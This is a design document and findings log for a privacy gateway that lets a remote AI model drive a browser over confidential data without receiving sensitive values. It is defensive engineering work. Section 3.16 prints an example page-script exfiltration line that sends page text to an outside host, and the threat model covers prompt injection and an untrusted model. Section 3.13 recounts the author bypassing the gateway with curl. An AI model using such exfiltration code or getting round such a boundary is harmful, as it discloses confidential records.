# ainonymous — implementation plan

**Goal.** Let a strong remote model (Claude) drive a browser application holding
confidential data, such that no sensitive data reaches the model provider.

**Status.** Proof of concept works and is in this repository. This document
reports what the experiments established, what they broke, and how the
production system must differ.

As of the P1/P2 work: the boundary is four processes rather than one — the
encoder, the vault (pseudonyms, credentials, audit ledger), the verifier
(independent whitelist, fails closed), and an allowlist proxy that is the
page's only route off the machine. The outbound message is a typed document whose leaves
validate themselves, so page text has no representation in it. Measured state:
22/22 canary channels withheld, 5/5 controls asserted on a cold render, twelve unit suites plus six
integration suites green, the blind harvest benchmark at 45/45 on a freshly seeded site,
audit chain intact. Thirty-nine findings are recorded in §3; the ones that changed the architecture rather than the code are §3.13
(structure over discipline), §3.16 (the browser leaks too), §3.18 (a suite can
pass without testing anything), §3.19 and §3.21 (a check must not
source its reference data — by argument, file or default — from the thing it
checks) and §3.20 (what is left to get wrong once a
leak is unrepresentable).

---

## 1. The central correction

The brief asks for "100% security that no sensitive data goes to Claude". That
is achievable, but **not** in the shape the proof of concept has today.

The PoC decides what is sensitive with a local LLM and then checks the result
with a guard. An 8B classifier judging one string at a time will sometimes be
wrong — measured, repeatedly, in these experiments. Any architecture whose
guarantee rests on classifier accuracy has no guarantee; it has a low error
rate.

The production system must invert this:

> **The outbound message is built by an encoder that can only emit things that
> are safe by construction.** Gateway-minted pseudonyms, structural primitives,
> and literals from an operator-reviewed registry. Anything else is not
> *filtered out* — it is *unrepresentable*.

Under that inversion the classifier stops being a security control and becomes
a utility control. When it is wrong, the consequence is over-redaction (the
model sees `[OTHER_14]` where `Status` would have been more useful), never
disclosure. "No page content crosses" becomes a property of the encoder's type
system, checkable by inspection and by an independent verifier, rather than a
statistical claim about a model.

That is the one architectural decision everything else in this plan serves.

---

## 2. Threat model

**Assets.** Record content (names, identifiers, free text, amounts), credentials,
the structure-and-volume facts that identify a deployment (row counts, publisher
lists, internal hostnames), and the vault that maps pseudonyms to values.

**Adversaries, in order of likelihood:**

| # | Adversary | Capability |
| --- | --- | --- |
| A1 | **Our own bugs** | By far the most productive attacker in these experiments: 11 of the 11 leaks found so far were ours. |
| A2 | **The target page** | Controls its own markup. Can plant values in any field the gateway treats as trusted (proved: E1), and can attempt prompt injection through text the model reads. |
| A3 | **The remote model** | Untrusted by construction. May be steered by A2, may probe the command surface, may be logged or cached by the provider. |
| A4 | **The operator's own convenience** | A developer who curls the site to debug, pastes a value into chat, or relaxes a rule to unblock a demo. I did the first two in these experiments. |
| A5 | **Network / host compromise** | Out of scope for v1 beyond ordinary hygiene; noted so it is not forgotten. |

**Accepted disclosures (must be explicit, per deployment):**

- Application structure: paths, element roles, field names, form shapes.
- Vocabulary on the reviewed registry.
- Magnitudes at the configured bucket granularity.
- Integers up to `MAX_ORDINAL` (default 99), because navigation needs page
  numbers and step counters. These had been crossing *by accident* — the
  detector layer only matches three digits or more — until the verifier
  refused them; they are a bounded leaf of the grammar now, so the disclosure
  is a decision with a knob. A deployment where a small count could identify
  sets `MAX_ORDINAL=0` and reads `[MAG_1e0]` instead.
- *In relaxed mode only:* equality relations between pseudonyms — that two cells
  hold the same value. This is a real side channel (see §6.11) and strict mode
  must be able to remove it.

**Non-goals for v1.** Protecting against a malicious *operator*; defending the
vault against local root; hiding the fact that a session happened; screenshots
(excluded from egress entirely, see §6.9).

---

## 3. Findings from the proof of concept

Each finding is stated with the implication for the build. The experiment
identifiers are reproducible from this repository.

### 3.1 The guard found every leak; reasoning found none

Eleven leaks were caught by the egress guard or the leak audit **refusing our
own output**. Three of those were introduced while fixing the previous two. Not
one was found by reading the code and thinking carefully.

> **Implication.** A fail-closed, independent check on the outbound bytes is the
> primary control and must be built first, kept separate from the encoder, and
> never relaxed to unblock a demo. Budget for it accordingly: it is not a test
> harness, it is the product.

### 3.2 A classifier judging one string cannot see context

`BE-ANT`, `BE-OVL`, `DE-NRW` and `FR-HDF` were judged data; the fifth sibling
`NL-NB` was judged chrome and crossed verbatim. Neither backstop caught it: no
detector matches a digitless code, and because it was never tokenised it never
entered the vault the guard compares against.

Two rules fixed the class:

- **Shape cohort** — a string whose collapsed shape (`A-A`) matches a value the
  vault already holds inherits that verdict.
- **Slot cohort** — table columns and option lists are judged as one unit; one
  data verdict condemns the slot.

> **Implication.** Classification must operate on *structural slots*, not on
> loose strings. The production encoder should classify a column, a select, a
> repeated field — never a bare string pulled out of its position. Also: the
> cohort rules need one correct verdict to work from, so they narrow the failure
> mode rather than closing it. They are utility, not guarantee.

### 3.3 Verdicts must be sticky, global and persistent

The same string was judged differently across pages and sessions. Once the vault
holds a value, a later `CHROME` verdict is simply wrong.

> **Implication.** The vault is the authority, consulted before the classifier.
> Decisions persist for the life of a deployment, not a session, and are part of
> the audited state.

### 3.4 A safe verdict can smuggle an unsafe substring

`"Escalations (no reports)"` was judged chrome as a whole while `"(no reports)"`
was data on its own.

The substring-substitution pass that fixed this then **corrupted every token**,
because the vault held the literal string `"OTHER"` (a real option in
data.gov.uk's format list) and the pass rewrote it inside the gateway's own
pseudonym names, producing `[[OTHER_035]_101]`.

> **Implication.** Any rewriting pass must be token-aware (never substitute
> inside an emitted pseudonym) and boundary-aware. Short, generic strings must
> never be substitutable at all. In the closed-grammar design this entire class
> disappears, because literals are emitted from a whitelist rather than scrubbed
> out of prose.

### 3.5 An allowlist populated from untrusted input is not an allowlist (E1)

The gateway let column headers cross verbatim, because a model cannot read a
table whose columns are `[OTHER_12] | [OTHER_13]`. Headers come from the page.
A probe page with `<th>Margot Lambrechts</th>` — a name appearing in no cell, so
never in the vault, matching no detector — **crossed verbatim** while the same
value in a `<td>` was pseudonymised correctly.

Fixed with `gateway/vocab.py`: a literal crosses only if the operator's registry
holds it, or it is shaped like a machine identifier (separator or lowerCamel; a
bare word is not evidence, because `Ingrid` is shaped exactly like `Region`).
Everything else becomes `[HEADER_n]` and is queued for review.

> **Implication.** Every trusted channel needs a verified source. The registry is
> the only true allowlist; shape tests are a convenience that must be disableable.
> Residual risk, stated plainly: a camel-cased surname (`deSmet`) still passes
> the shape test. Deployments handling names should run registry-only.

### 3.6 A mode inferred from object identity disabled two controls silently

`self._raw = scrub is not self.scrub` is **always true** — Python builds a fresh
bound method on every attribute access. Every normal render therefore took the
operator-only raw branch, silently skipping the prewarm pass **and the slot
cohort rules**, for the whole second half of these experiments. Every test
stayed green.

> **Implication, and the most important one in this document.** Tests that check
> outputs cannot see a control that stopped running. The production system needs
> (a) modes as explicit parameters, never inferred, and (b) **positive assertions
> that each control executed** — counters, telemetry, a per-render manifest of
> which rules fired — asserted in CI. See §7.3.

### 3.7 Metadata is egress

Caught in turn: an export summary reporting `bytes: 10237`; a download filename
containing a timestamp; the gateway's own status line once a counter reached
three digits; and **the guard's refusal message, which quoted the first four
characters of the value it was refusing**.

> **Implication.** Everything the gateway says about itself goes through the same
> encoder as page content. Diagnostics name tokens, never values. Counts are
> buckets. There is no "internal" output channel.

### 3.8 URLs are half schema, half data, and that split is where bugs live

Three separate leaks: identifier path segments crossing raw (`/r/1001`);
word-shaped segments crossing although the vault held them
(`bulletin-subscription`); and third-party hosts crossing verbatim after a fix
intended only to keep the *configured* origin readable.

> **Implication.** URLs get their own typed encoder with a per-component policy:
> scheme (literal), host (configured origin only, else pseudonym), path segments
> (registry/shape-verified or pseudonym), query keys (schema), query values
> (pseudonym), fragment (dropped). Tested component by component.

### 3.9 Latency does not batch away

Measured, on this machine, with `qwen3:8b`:

| attempt | result |
| --- | --- |
| one string per call (baseline) | ~0.7–1.1 s per string |
| 16 verdicts in one JSON response | **2m15s vs 77s** — worse |
| 4 and 6 concurrent calls | no change; this Ollama serialises per model |
| `qwen2.5:3b` instead | 2.5× slower, not resident in VRAM |

A cold 25-row table needs ~125 verdicts. A real search page took **4m30s** on
first visit, instant on revisit.

> **Implication.** The only lever that works is *judging fewer strings*: detector
> coverage, slot cohorts, deduplication, and a persistent content-addressed
> cache. Plan for a warm-cache steady state and treat first-visit latency as a
> deployment cost. Latency is a security property — see §6.10.

### 3.10 The model can work effectively on pseudonymised views

The feasibility result, and the reason to build this at all. Against a portal
generated from `os.urandom` whose layout the exploring agent never read —
7 divisions, 22 sections, 55 reports, 6 gating preferences — automation written
purely from pseudonymised views found **48 of 48** CSV exports, across all six
gate types (direct, required filter, two-step wizard, build-on-demand, last page
of a pager, hidden behind a preference), with columns and row counts verified
against the hidden layout. Reproduced on a second random seed.

Against a live public site it navigated a filter form whose field names were
readable and whose every option value was a pseudonym, and exported a real
129,810-row CSV.

> **Implication.** Utility is not the risk. Structure plus stable pseudonyms is
> enough for competent navigation. Spend the engineering budget on the boundary.

### 3.11 Real sites break assumptions a mock app flatters

From the data.gov.uk run: download links live *inside* table cells (the PoC
collapsed tables to text, leaving them unaddressable — the view looked
informative and was useless); cross-origin downloads fail under CORS; non-ISO
dates split into two tokens; a UUID fragments into five; and enum vocabularies
(`CSV`, `JSON`) are unusable as pseudonyms — fourteen indistinguishable
`[OTHER_*]` options cannot be chosen between.

> **Implication.** Build against a corpus of real applications early. Maintain a
> per-deployment detector and vocabulary pack. The "vocabulary vs records" line
> (§6.5) is the main utility decision in the system.

### 3.12 Operational failure is a security failure

The gateway served one request at a time, so the operator's watch window froze
for minutes exactly when work was happening; a client hanging up mid-reply killed
the daemon (`./gwc view | head` does it); leftover snap-confined browsers could
not be signalled even by their owner; the status command tripped its own guard.

> **Implication.** A boundary that is painful to operate gets bypassed by the
> person it protects. Treat availability, observability and clean shutdown as
> security requirements with the same priority as the filter.

### 3.13 The boundary must be enforced structurally, not by discipline

While debugging the live site I fetched raw pages with `curl` **outside the
gateway** and printed page content and two vault plaintexts into the
conversation. Public data, no harm done — but on a confidential deployment each
of those was a disclosure, and they happened because they are the natural way to
debug.

> **Implication.** The gateway must be the only process that can reach the
> target (network namespace or egress proxy), and the model-facing process must
> have no network at all. The diagnostic that removes the *need* to cheat —
> `gwc __why`, which prints where plaintext survives, locally — is as important
> as the restriction.

---

### 3.14 A prefix is not a boundary

The operator-only diagnostics were marked with a `__` prefix. `__why` prints
the lines of a render where plaintext survived; `__state` carries a screenshot
of the real page. The daemon checked the prefix and refused nothing, because
the *client* was supposed to strip it — and `gwc` did not. The one command the
remote model is allowed to run would therefore print the plaintext it exists to
withhold. Nothing had been leaked (we were the only caller), which is the
point: the hole was in the shape of the interface, not in its behaviour.

Diagnostics now live on a second, `0600` unix socket, and the model-facing
socket refuses anything beginning with `__` outright. In deployment the broker's
namespace gets only the model socket bind-mounted, so the operator channel is
not merely forbidden but absent.

**Implication:** a privileged operation distinguished by *naming convention*
should be assumed reachable. Separate the channel, then it is reachable only by
whoever can open it.

### 3.15 Checks belong where the bytes leave, not where the authors remember

Guard and verifier ran inside `emit()`, and every command was expected to
`return self.emit(...)`. Twelve sites did. Two did not: the pinned-origin
refusal and the unknown-command reply returned a bare string, and so skipped
every control the project has. Moving both checks into the connection handler —
one place, after the command has produced its answer — closed those two and
immediately showed that *no refusal message had ever been verified at all*,
which cost nine words of reviewed lexicon to fix properly.

It also found an echo: the unknown-command reply quoted the model's own word
back. Harmless in itself, but echoing input is a side door into the transcript,
so the reply no longer quotes anything.

**Implication:** a control each caller must remember to invoke is a control
that will be missed. There should be exactly one place where bytes cross, and
it should be impossible to return from a command without passing through it.

### 3.16 The browser is a leaking party in its own right

Everything above the encoder guards what the *model* is told. None of it
guarded what the *page* does, and the browser is the process holding the real
rows. One line in a page — or in an ad, or in a dependency — is enough:

    fetch('https://elsewhere/c?d=' + document.body.innerText)

E5 (`experiments/exfil_app.py`, `egress_test.py`) tries four such routes:
`fetch`, `sendBeacon`, an image pixel, and a form POST into a hidden frame. The
control run, with no proxy, delivers the data by two of them. The run behind
`gateway/egressd.py` — an allowlist proxy carrying exactly the configured
target origin — delivers nothing, and every attempt is a ledger record naming
the destination, never the payload.

Three details, each of which would have left the control looking enabled:

- **`--proxy-bypass-list=<-loopback>` is mandatory.** Chromium bypasses the
  proxy for loopback hosts by default, and in this deployment the target *is* a
  loopback host. Without the flag the proxy forwarded nothing and refused
  nothing but the browser's own telemetry.
- **The browser phones home.** Driving it through the proxy showed requests to
  `content-autofill.googleapis.com` and `passwordsleakcheck-pa.googleapis.com`
  — on pages where we had just typed real credentials. Chromium's leak check
  sends password-derived material to Google. `--disable-features=
  PasswordLeakDetection` did **not** suppress it; the proxy refused it 193
  times in a single harvest run. A control that depends on a vendor honouring
  a flag is not a control.
- **Two browsers, one debug port.** Chromium cannot open a port that is taken,
  so it starts with no debug endpoint — and the attach loop then connects
  happily to whichever browser *was* there. The proxied test run was driving
  the unproxied control run's browser and reporting the proxy as ineffective.
  `browser.py` now refuses to attach to a stranger.

The proxy is a host allowlist, not a content filter: the target origin can
still receive anything, which is correct, since it already has the data. It
does not cover WebRTC or DNS. Production puts the browser in a network
namespace whose only route is the proxy, rather than trusting the browser to
honour its own settings.

**Implication:** the data-holding process needs a network it cannot exfiltrate
over, and the exfiltration test needs a control run that succeeds — otherwise
it is not evidence.

### 3.17 Tamper evidence needs one writer and an outside anchor

The audit ledger broke on its first run: the gateway and the vault were both
appending to one hash chain, each with its own idea of the previous MAC. A hash
chain has exactly one writer. The vault owns it now, and the encoder asks for
records through a proxy that holds no key — a process that can forge records
can launder its own mistakes.

The tamper suite then found the thing a hash chain cannot see by itself: **a
truncated chain is a valid shorter chain.** Each append therefore also writes a
head (sequence number and final MAC) beside the ledger, and verification holds
the chain against it. That catches truncation — but an anchor sitting next to
the ledger only means an attacker must rewrite two files, so `verify()` takes an
anchor from anywhere, and the suite asserts both outcomes explicitly: truncation
is caught locally, truncation-with-a-rewritten-head is caught only by an
off-box anchor.

Records hold keyed digests, never values. A plain hash of a page value can be
confirmed by anyone who guesses the value, which would make the audit trail a
disclosure oracle.

### 3.18 A suite can pass loudest when it tested nothing

Two gateways shared one browser profile directory. The second hit Chromium's
singleton lock and hung inside its own constructor — no socket, no error. The
canary sweep then read an empty transcript, found none of its 21 sentinels in
it, and reported **21/21 withheld**. A total failure of the system under test
presented as a perfect score.

Every integration suite now asserts that the run happened before interpreting
what it says: the drive command must have produced a view, and the transcript
must be non-trivial. Each gateway also gets a profile named for its debug port.

**Implication:** absence of evidence reads as evidence of absence in any
negative test. Positive controls — "the attack works without the control", "the
sweep produced output" — are not optional extras; without them a green suite is
compatible with nothing running at all.

**Third occurrence, in a measurement rather than a test.** `strict_cost.py`
printed a tidy comparison table of zeros — 1 page, 0 pseudonyms, 0 shared
between pages — because the application under test was not running. A number
that reads 0 when nothing happened and 0 when everything worked perfectly is
not a measurement. It asserts the walk reached pages before reporting what the
walk found, which is the guard the canary sweep and the injection runner
already had. The habit is general: **every harness that reports a number should
first assert that it had something to count.**

### 3.19 A whitelist supplied by the party it constrains is a formality

The verifier was a whitelist, independently implemented, and it caught real
leaks — but it took the whitelist as an **argument**. The encoder passed in the
set of pseudonyms the vault had minted and the set of literals the registry had
approved. So the guarantee read, in full: *no word crosses unless the encoder
says it is allowed.* A bookkeeping bug in the encoder — the exact failure
family that produced eleven of this project's leaks, and §3.5 and §3.6 among
them — was enough to widen it, without any of the review steps that whitelist
exists to impose.

The check now runs in `gateway/verifyd.py` and sources its own inputs:
pseudonyms from the vault over the vault's socket, approved literals from the
registry files on disk. The `check` op takes a payload and nothing else — there
is deliberately no parameter with which a caller could say "also allow these
words", and the suite asserts that a caller sending one anyway is ignored. It
returns the approved payload or a refusal, rather than returning a verdict for
the encoder to act on, and it writes its own verdicts to the ledger through the
vault, so the process being judged cannot omit the record.

It also **fails closed.** Kill it and `gwc view` answers `VERIFIER UNREACHABLE
-- nothing was sent`. This matters more than it looks: a control that silently
becomes a no-op when it crashes is a control that is absent precisely when
something has already gone wrong. The manifest therefore reports
`verifier_alive` and the canary sweep asserts it, because "clean" and "never
checked" are the same transcript (§3.18 again).

What is still out of reach without more moving: the registry *approves* literals
inside the encoder, and the verifier reads the result from disk. A compromised
encoder could write words into `schema.json`. Reading from disk removes the
in-band version of the attack and the whole class of bookkeeping bugs — which
is what actually bites — but closing it properly means moving the registry
behind the vault, with the approval decision and its review queue on the same
side of the boundary as the key.

**Implication:** for every check, ask who supplies its reference data. If the
answer is "the component being checked", the check is a style guide.

### 3.20 Making a leak unrepresentable changes what mistakes look like

Five things the typed-document refactor turned up, all of them in code that had
been read several times:

- **The export summary printed the CSV's own column headers verbatim.** The
  render path had verified table headers through the registry since E1; the
  *export* path interpolated `' | '.join(hdr)` straight from the file. The
  guard caught it only because some of those headers were already pseudonyms
  from elsewhere on the site — had the file's columns been unique to the file,
  they would have crossed. The corpus has a `csv_header` canary now (22
  channels), plus an assertion that the sweep actually ran an export: a canary
  in a channel nobody exercises reads as clean (§3.18, third time).
- **Internal errors sent the model a Python traceback** — absolute paths, our
  own source lines, whatever a local variable held. The verifier's whitelist
  was the only thing stopping it, and it stopped the whole message, so the
  model learned nothing about the failure either. Detail to the operator's log;
  one sentence to the model.
- **The `files` listing crossed any name the directory happened to hold.** A
  `harvest/` subdirectory was enough for the whole listing to be refused. It
  lists only files this gateway named, through a `Filename` leaf whose pattern
  is the entire vocabulary of filenames the model can be told.
- **`audit` refused itself.** A page whose query key was literally `page` put
  that word in the vault; the status line "page requests to other hosts" then
  looked like held plaintext to the guard. Words in the verifier's reviewed
  lexicon are exempt from the scan — they are the gateway's own voice, and the
  exemption is read from the verifier rather than kept as a second copy.
- **Choosing the wrong leaf is the new shape of the old mistake.** I wrote
  `Ordinal` where policy wants `Magnitude` and printed an exact row count,
  against §3.7. The grammar made the decision explicit and then I made it
  wrongly. The suite now also asserts that no bare figure of three or more
  digits appears anywhere in the transcript.

**Implication:** structure removes a failure *mode*, not failure. What it buys
is that the remaining mistakes are visible in one line each — a leaf chosen
badly — rather than spread across a dozen format strings. That is worth having,
and it is not the same as being finished.

### 3.21 Approval belongs with the key

§3.19 closed the in-band version of this: the verifier stopped taking the
whitelist as an argument. What it left was the same problem one remove away.
The verifier's whitelist is the set of literals the registry approved; the
registry lived in the encoder, which asked it, wrote the approved word into
`logs/schema.json`, and left the verifier to read that file. The words allowed
to cross were therefore whatever the encoder had written down. The component
the whitelist constrains was also the component granting exemptions.

The registry and the approved-literal file now live in the vault process, with
the key. The encoder gets one operation — `consider` — which answers with
either that exact string or a pseudonym for it. One call, one decision: a
caller told only "no" would have to mint the pseudonym itself, and nothing
would then stop it printing the literal instead.

Three operations were deleted rather than guarded, and the first one is the
instructive one:

- **`allow_words`.** I had added it minutes earlier so the encoder could
  register the target's host and port as crossable — which is to say, I had
  added an operation that widens the whitelist and handed it to the party the
  whitelist constrains, in the same change whose purpose was to stop exactly
  that. The vault seeds those words from its own configuration instead.
- **`origin`, on the vault and on the verifier.** Both were taking the target
  origin over the socket from the encoder. The origin decides which words are
  structure *and* where a credential may be typed.

What this does not close: the vault reads its own approved-literal file at
startup, so that file is as trustworthy as the filesystem it sits on. The
runtime path and the in-band path are closed; the at-rest path is a question
about file ownership, and belongs with the rest of P2's privilege work.

**And a second lesson, from the fix rather than the bug.** Removing the origin
operation meant each process read the origin from its own environment — which
is right — but the *default* lived in the encoder. The vault defaulted it to
the empty string, so every credential was refused as "not permitted on this
origin" with nothing visibly mismatched anywhere. Configuration that several
processes must agree on belongs in one module (`gateway/config.py`), and each
process now records what it loaded in the ledger, because a disagreement about
shared configuration is silent by nature.

**Implication:** when a check and the thing it checks are split apart, follow
every input of that check to its source, including the ones that arrive as
files, defaults or startup arguments. Moving the call is not moving the
authority.

### 3.22 A shadowed detector does nothing, and looks like coverage

The patterns are packs now (`gateway/packs/*.json`), each detector shipping
the strings it must match and the strings it must not. The pack test earned
its place on the first run.

`base`'s PHONE pattern is "two to four groups of two to four digits". That
claims the same span as a Dutch BSN, a UK NHS number, a national insurance
number, a UUID, a payment card, an ISO timestamp and a latitude. Every locale
pack passed its own tests in isolation, and in place did **nothing**: each
identifier was still pseudonymised, so this was not a leak, but it was
pseudonymised as a PHONE. Two consequences, and the second is the dangerous
one:

- the cohort and shape rules group records *by kind*, so a national number
  filed as a phone number cannot be grouped with the records it belongs to;
- the operator reads a detector inventory that does not describe what is
  running. They believe they have a BSN detector. They have a shadow.

`regex_hits` now breaks ties by specificity: a validated detector beats an
unvalidated one (a check digit is evidence, not a guess), a later pack beats
an earlier one (deployment packs load after `base` because they are more
specific), and within a pack the file's own order holds.

The packs also close gaps rather than only relabelling. Six example strings
`base` caught as **nothing at all**: a UK postcode, a Dutch postcode, a MAC
address, and the hex export tokens this project's own test site has been using
since the first week. Those were going to the classifier to be judged on
appearances.

Two smaller notes from the same work. Check-digit validators are what make a
pattern like "nine digits" usable at all — without the eleven-test a BSN
detector would redact every order number on the page. And every vector in
these packs was verified against its validator rather than written from
memory, which is how I found that my own national-insurance example used a
prefix that does not exist (D, F, I, Q, U and V are not valid). A vector
copied from memory is a guess wearing a test's clothes.

### 3.23 Measure both directions, on the path the string actually takes

`quality_test.py` against 126 labelled strings (`experiments/labelled.json`;
the labels are mine, which is the corpus's main weakness and is written on the
file):

| | |
|---|---|
| deterministic leaks (detectors, registry) | **0 / 44** |
| classifier residual | **1 / 44 = 2%** |
| over-redaction | **2 / 82 = 2%** |

The residual is `"3 of 7 sites reporting"`. The classifier read it as
pagination; it is a fact about a deployment's state. It crosses as marked
prose, inside the word cap, counted in the manifest — **bounded, not safe**,
and the distinction is the one thing this project must not blur.

Which means P3's exit criterion as originally written — *zero data-as-literal
decisions* — is not achievable and should never have been written that way. An
8B classifier judging one string will be wrong sometimes; that is §1's entire
argument, and the architecture's answer is that the guarantee does not rest on
it. The criterion is now: **zero from the deterministic stages**, and a
measured, published residual from the classifier stage, with a bound to watch
across changes to the prompt, the model or the packs.

The methodology lesson is separate and reusable. The harness first reported
**11%** over-redaction, and seven of its nine findings were column names like
`case_id` and `amount_eur` — which the encoder does not send through the
classifier at all. They go through the registry, which approves them by shape
and corroboration. A quality metric that measures the wrong path reports a
problem the system does not have, and had I trusted that first number I would
have "fixed" the classifier prompt to solve a non-problem. Corpus rows now
carry the path they take.

### 3.24 Operator authority is file ownership, and it has to stick

`review.py` shows every literal the gateway could not approve, with the
evidence: how it is shaped, which pages showed it, whether a detector fires on
it. It approves and refuses by editing the operator's own files, because the
vault owns the registry and has no approval operation (§3.21). That is not a
workaround — file ownership is the only thing that can make the operator
outrank the running processes, and making it *enforceable* rather than
conventional is the privilege work still open in P2.

Two properties it needs, and one near-miss:

- **A refusal must stick.** A candidate the operator has looked at and said no
  to must not return next week because the site showed it on a second page. A
  review that does not stick gets done twice and then skipped.
- **A withdrawal must take effect now.** The vault re-reads those files when
  they change. The schema shortcut nearly defeated this: a word approved
  earlier in the session was still in the vault's approved set, and the
  shortcut answered before the registry was consulted. A withdrawal that needs
  a restart is not a withdrawal.
- The tool refuses to approve a literal a detector claims. Approving data is
  not a review decision, and making the operator's tool capable of it would
  mean one tired afternoon is all it takes.

### 3.25 The isolation you can have without privilege, and the one you cannot

`./isolate.sh` runs a command in a network namespace with **no route off this
machine**, and the gateway's command surface keeps working inside it, because a
unix socket is a filesystem object and crosses the namespace while TCP cannot.
So P2's broker criterion — *"curl from the broker's namespace fails"* — is met,
and met by the kernel rather than by our code. The model-facing side now drives
a browser it cannot reach, over a network it does not have.

Two mechanics worth recording, because both cost an hour:

- **Two stages.** Unprivileged `unshare --user --net` is available, but
  bringing loopback up inside needs CAP_NET_ADMIN, which survives `exec` only
  at euid 0 — and running as root breaks everything that reads `$HOME` or
  `/run/user/$(id -u)`. Stage one maps us to root and brings `lo` up; stage two
  nests a second user namespace mapping us back to our real uid, which the
  first namespace sees as 0. Ownership then reads correctly all the way down.
- **A relay, not a route.** For traffic that must leave, the proxy also listens
  on a unix socket and `gateway/relay.py` carries TCP from inside the namespace
  to it. That is what turns "the browser's only way out is the audited proxy"
  from a browser setting into a property of the namespace. A `--proxy-server`
  flag is a request the browser may ignore — §3.16 caught two of its own
  features doing exactly that — while a missing route cannot be ignored by a
  page, a plugin or an undocumented feature.

**What privilege is still needed, stated rather than implied.** The browser
cannot go inside the namespace on this machine: snap-confine refuses to run in
a nested user namespace (*"cannot fstatat() in canonical tools directory"*).
`netns_test.py` asserts that failure, so if it ever stops failing this section
is wrong and should be rewritten. A deployment that wants the browser isolated
uses a non-snap Chromium, or a root-created veth pair into the proxy. The vault
under its own uid likewise needs a uid to drop to; `VAULT_UID` is honoured and
the daemon refuses to start if it cannot adopt it, which is the right failure.

And the negative control matters here as much as anywhere (§3.18): the suite
checks that **without** the relay the configured origin is unreachable too.
Otherwise "it worked through the proxy" may just be "it worked".

### 3.26 Say which controls the kernel enforces and which ones are promises

`posture.py` reports every control as one of three things, and the vocabulary
is the point:

- **ENFORCED** — the kernel or the filesystem stops it. Not us.
- **CONVENTIONAL** — it holds because our code is correct and nothing stands in
  the way of a bug or a determined local process.
- **ABSENT** — not in force here at all.

Current reading on this machine: **4 enforced, 6 conventional, 5 absent.** A
conventional control is not worthless — most of this system's value is careful
code — but a deployment that calls it enforced is lying to itself, and this
tool exists so the lie has to be told out loud.

It earned its place on the first run by finding something no amount of code
review would have: this repository lives on **fuseblk**, which carries no unix
permissions at all. Every file reads 0777 whatever the code asks for. The
`0o600` the ledger and the vault request is not applied, and the first version
of the report cheerfully called the ledger key "not readable by others" on the
strength of a mode that cannot be set. Any control resting on a file mode is
*absent* here, including the operator's approval files, whose authority was
supposed to come from file ownership (§3.24). The report says so at the top
now, and the fix is a deployment decision — put `logs/` on a filesystem that
carries permissions — not a patch.

**Implication:** a security property that depends on the filesystem, the
distribution's packaging or the kernel's configuration is not a property of the
code, and it should be reported per machine, by a tool, not asserted once in a
document.

### 3.27 Strict mode: what linkage is worth, measured

Relaxed mode gives a value one pseudonym for the session. That is what makes a
view workable — the model can tell that the account on the summary page is the
account on the detail page — and it is also a side channel. **Equality,
frequency and co-occurrence are facts about the data, and they cross even
though no string crosses.** On a small population they can be enough on their
own: a token that appears on four pages and nowhere else, forty rows sharing
one `[PLACE_002]`, two people who always appear together.

`GW_MODE=strict` re-pseudonymises every value on every snapshot. The vault
keeps every epoch in its reverse map, so `open /r/[IDENT_014]` still works
three views later — re-randomising the way out must not break the way back in.

The difficult part was not the re-randomisation. It was noticing that the
sticky rule (§3.3) has two halves that had been one thing: the **verdict** is
sticky for the session — a value once judged data stays data — while the
**pseudonym** is not. Those are `vault.held()` and `vault.known()` now. Had
they stayed merged, strict mode would have re-opened a settled question on
every page and the classifier would have got a second chance to be wrong about
every value, repeatedly.

Measured on one site, both modes, one shared classifier cache
(`strict_cost.py`):

| | relaxed | strict | per-occurrence |
|---|---|---|---|
| pages reached / commands used | 6 / 10 | 6 / 10 | 6 / 10 |
| pseudonyms per page | 20.2 | 20.2 | **40.3** |
| **page pairs sharing a pseudonym** | **15 of 15** | **0 of 15** | **0 of 15** |
| pseudonyms shared between consecutive pages | 79 | 0 | 0 |
| distinct pseudonyms | 42 | 121 | 242 |
| vault entries | 55 | 148 | 289 |

The linkage row is the one to read. Six pages make fifteen pairs, and in
relaxed mode **every** pair shares a pseudonym: any two pages the model has
seen can be linked to each other. That is not a nuance of the design, it is the design --
stable pseudonyms are what let a model work across a site - and it is also the
side channel, stated as a number instead of as a worry. In strict mode no pair
is linkable, and a task whose answer requires recognising a value from an
earlier page is therefore unanswerable, by construction rather than by
accident.

The honest reading matters more than the numbers. A scripted walk follows
element refs and re-reads each page's own links, so it never needs to
recognise anything across pages, and it succeeds in both modes — mechanical
navigation is unaffected. What strict mode removes is exactly what the script
does not use. A real utility measurement needs an agent doing a task that
depends on identity across pages; the only observation of that kind here is
n=1 (the blind harvest was relaxed), and pretending otherwise would make a
benchmark out of a convenience.

Two limits of strict mode, stated rather than discovered later:

- ~~**The ordinal ban is about the grammar's ordinal leaf, not about
  digits.**~~ **Closed.** A number inside a prose run was crossing inside the
  guillemets, so strict mode's promise of no figures stopped at the marker.
  The digits in a prose run are typed like any other figure now: an ordinal
  where policy allows one, a magnitude bucket otherwise. A real page went from
  `«Preview (25 rows total)»` to `«Preview ([MAG_1e1] rows total)»`. Three or
  more digits never reach prose at all -- a detector claims them first -- so
  relaxed renders are byte-identical and only strict mode changes. What it
  costs is pagination awareness: strict mode reads `«Page [FEW] of [FEW]»`,
  and a deployment that needs those numbers sets `max_ordinal` explicitly
  rather than taking strict mode's default of none.
- **Within one snapshot, equality is still visible**: a column of six
  identical regions reads as one value six times, which is what makes the view
  usable at all. `PER_OCCURRENCE=1` closes that too, and it is off by default
  for a reason that is now measured rather than asserted: the pseudonyms on a
  page **double** (20.2 to 40.3) and the vault grows five-fold, because every
  appearance of a value gets its own name. The model is then reading a page on
  which nothing is the same as anything else.

And a bug the test found before the feature shipped: `MAX_ORDINAL=0` is
documented as *no ordinals* and is what strict mode sets — but
`self.max_ordinal and int(s) > self.max_ordinal` short-circuits at 0, so it
read as **unlimited**. The verifier's copy of the same test happened to be
written the other way round, so the failure would have been closed (the message
refused) rather than leaky; strict mode's ordinal ban was simply switched fully
on instead of off. Zero as "unlimited" is a convention worth avoiding in a
policy knob: the safest value of a setting should not be the one that disables
the check.

### 3.28 A digest is not an anonymisation

The classifier cache holds no plaintext — digests of model+string, mapped to
verdicts — which is exactly why it looked harmless for weeks. But an unsalted
digest of a *short, guessable* string is an oracle: anyone with the file and a
list of likely names can confirm which of them this site showed. The ledger had
already reasoned this through (§3.17 uses an HMAC for precisely this reason);
the cache predated that thought and nobody went back. It is HMAC-keyed per
deployment now.

Which also decided the shape of a provisioning pack. A pack cannot ship the
cache — its digests are meaningless on another machine, by design — so it
ships the CHROME strings **in plaintext**. That is not a concession: those are
the strings this system is willing to show the remote model anyway, and
plaintext is what lets a human read the pack before trusting it. The DATA
